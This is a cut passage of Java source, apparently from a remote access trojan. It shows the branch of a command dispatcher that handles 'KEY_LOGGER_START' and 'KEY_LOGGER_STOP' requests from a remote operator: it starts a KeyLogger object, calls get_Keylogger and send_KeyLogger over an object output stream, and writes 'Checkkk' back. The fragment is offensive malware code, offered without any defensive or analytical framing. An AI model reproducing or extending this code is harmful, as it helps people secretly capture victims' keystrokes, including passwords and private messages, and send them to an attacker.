                        }else if(request.equals("KEY_LOGGER_START")) {
				Connection.keyLogger = new KeyLogger(oos,record);
				Connection.keyLogger.get_Keylogger(oos);
			} else if(request.equals("KEY_LOGGER_STOP")) {
				Connection.keyLogger = new KeyLogger(oos,record);
				Connection.keyLogger.send_KeyLogger();
				oos.writeObject("Checkkk");